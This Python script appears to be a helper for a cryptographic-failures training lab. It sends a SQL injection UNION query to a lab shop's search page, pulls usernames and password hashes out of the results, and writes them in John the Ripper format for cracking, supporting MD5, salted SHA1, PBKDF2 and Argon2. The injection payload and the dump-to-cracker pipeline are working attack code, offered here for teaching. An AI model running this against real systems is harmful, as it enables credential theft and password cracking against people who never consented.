#!/usr/bin/python3 -I
"""Take the shop's password dump and write the file John reads (the attacker's helper for the A02 hashing
lessons).

    john-dump.py <variant>/<mode> [--known <user>:<password>] [--salt <salt>] [-o <file>]

Fetches the lesson's results page, the one the UNION query in the victim-link shows (the shop's search,
asked for username, 0, password_hash of the mode's rows), reads each row's name and description cell and
writes one John line per row to ~/<variant>-<mode>.txt (-salt.txt with --known), by what the row holds:

    32 hex digits                    user:<hex>                                     raw-md5
    <salt>$<32 hex digits>           user:$dynamic_4$<hex>$<salt>                   dynamic_4
    40 hex digits                    user:<hex>                                     raw-sha1
      with --salt <s>                user:$dynamic_25$<hex>$<s>                     dynamic_25
      with --known <u>:<p>           only u's row, as u:$dynamic_24$<hex>$<p>       dynamic_24
    pbkdf2_sha1$<n>$<salt>$<hex>     user:$pbkdf2-hmac-sha1$<n>.<salt as hex>.<hex> pbkdf2-hmac-sha1
    $argon2id$...                    user:$argon2id$...                             argon2

then prints the lines and the john command's --format.
"""

import argparse
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from html.parser import HTMLParser

SHOP = "http://10.68.0.11:3000"
# No proxy from the environment: the tools talk to the lab addresses directly.
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))
TIMEOUT = 15
MAX_PAGE = 512 * 1024
MAX_PAGES = 20
SCOPE = re.compile(r"[a-z0-9-]{1,60}/(?:vulnerable|naive|fixed)")
MD5 = re.compile(r"[0-9a-f]{32}")
SALTED_MD5 = re.compile(r"([A-Za-z0-9._-]{1,64})\$([0-9a-f]{32})")
SHA1 = re.compile(r"[0-9a-f]{40}")
PBKDF2 = re.compile(r"pbkdf2_sha1\$([0-9]{1,9})\$([^$\s]{1,64})\$([0-9a-f]{20,128})")
ARGON2 = re.compile(r"\$argon2id\$\S{20,300}")


def fail(message):
    sys.exit("john-dump.py: %s" % message)


class Rows(HTMLParser):
    """The cells of each table row that has data cells."""

    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.rows = []
        self.cells = None
        self.cell = None

    def handle_starttag(self, tag, attrs):
        if tag == "tr":
            self.cells = []
        elif tag == "td" and self.cells is not None:
            self.cell = []

    def handle_data(self, data):
        if self.cell is not None:
            self.cell.append(data)

    def handle_endtag(self, tag):
        if tag == "td" and self.cell is not None and self.cells is not None:
            self.cells.append("".join(self.cell).strip())
            self.cell = None
        elif tag == "tr" and self.cells is not None:
            if len(self.cells) >= 2:
                self.rows.append(self.cells[:2])
            self.cells = None


def parse_rows(page):
    """[name, description] of every table row of a results page."""
    parser = Rows()
    parser.feed(page)
    parser.close()
    return parser.rows


def john_line(name, text, known, salt):
    """(line, format) for one row, or None for a row that holds no hash (or, with --known, is not the known user's)."""
    if MD5.fullmatch(text):
        return "%s:%s" % (name, text), "raw-md5"
    m = SALTED_MD5.fullmatch(text)
    if m:
        return "%s:$dynamic_4$%s$%s" % (name, m.group(2), m.group(1)), "dynamic_4"
    if SHA1.fullmatch(text):
        if known:
            user, _, password = known.partition(":")
            return ("%s:$dynamic_24$%s$%s" % (name, text, password), "dynamic_24") if name == user else None
        if salt:
            return "%s:$dynamic_25$%s$%s" % (name, text, salt), "dynamic_25"
        return "%s:%s" % (name, text), "raw-sha1"
    m = PBKDF2.fullmatch(text)
    if m:
        return "%s:$pbkdf2-hmac-sha1$%s.%s.%s" % (name, m.group(1), m.group(2).encode().hex(), m.group(3)), "pbkdf2-hmac-sha1"
    if ARGON2.fullmatch(text):
        return "%s:%s" % (name, text), "argon2"
    return None


def convert(rows, known=None, salt=None):
    """(John lines, john --format) for the rows of a results page; ([], None) when none holds a hash."""
    lines, formats = [], []
    for name, text in rows:
        found = john_line(name, text, known, salt)
        if found:
            lines.append(found[0])
            formats.append(found[1])
    return lines, (formats[0] if formats else None)


def fetch(scope):
    """The name and description cells of every row the UNION query returns for `scope`, page by page."""
    query = "x' UNION SELECT username, 0, password_hash FROM nordvik_a02.password_store WHERE scope = '%s' -- -" % scope
    rows, seen = [], set()
    for number in range(1, MAX_PAGES + 1):
        url = "%s/v/%s/search?%s" % (SHOP, scope, urllib.parse.urlencode({"q": query, "page": number}))
        try:
            with OPENER.open(url, timeout=TIMEOUT) as res:
                page = res.read(MAX_PAGE).decode("utf-8", errors="replace")
        except (urllib.error.URLError, OSError) as e:
            fail("could not read the results page: %s" % getattr(e, "reason", e))
        for row in parse_rows(page):
            if row[0] not in seen:
                seen.add(row[0])
                rows.append(row)
        if ">Next</a>" not in page:
            break
    return rows


def write_dump(path, lines):
    """Writes John's file, and empties the pot file beside it (same name, .pot): the lessons' fences keep one
    pot per file, and cracks left by an earlier run would make the next one print "No password hashes left"."""
    with open(path, "w", encoding="utf-8") as f:
        f.write("".join(line + "\n" for line in lines))
    with open(os.path.splitext(path)[0] + ".pot", "w", encoding="utf-8"):
        pass


def main(argv):
    p = argparse.ArgumentParser(prog="john-dump.py", description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("scope")
    p.add_argument("--known")
    p.add_argument("--salt")
    p.add_argument("-o", dest="output")
    args = p.parse_args(argv)
    if not SCOPE.fullmatch(args.scope):
        fail("expected <variant>/<mode>, for example sha1-static-salt/vulnerable")
    if args.known and args.salt:
        fail("use --known or --salt, not both")
    if args.salt and not re.fullmatch(r"[A-Za-z0-9._-]{1,64}", args.salt):
        fail("--salt is letters, digits, . _ - only, at most 64")
    if args.known and not re.fullmatch(r"[A-Za-z0-9._-]{1,40}:\S{1,100}", args.known):
        fail("--known is <user>:<password>")
    rows = fetch(args.scope)
    if not convert(rows)[0]:
        sys.exit("No rows: is the scope right?")
    lines, fmt = convert(rows, args.known, args.salt)
    if not lines:
        sys.exit("No row for %s: is the user name right?" % args.known.split(":", 1)[0])
    default = "~/%s%s.txt" % (args.scope.replace("/", "-"), "-salt" if args.known else "")
    path = os.path.expanduser(args.output or default)
    write_dump(path, lines)
    print("\n".join(lines))
    shown = path.replace(os.path.expanduser("~"), "~", 1) if path.startswith(os.path.expanduser("~") + "/") else path
    print("→ %s  (john --format=%s)" % (shown, fmt))


if __name__ == "__main__":
    main(sys.argv[1:])
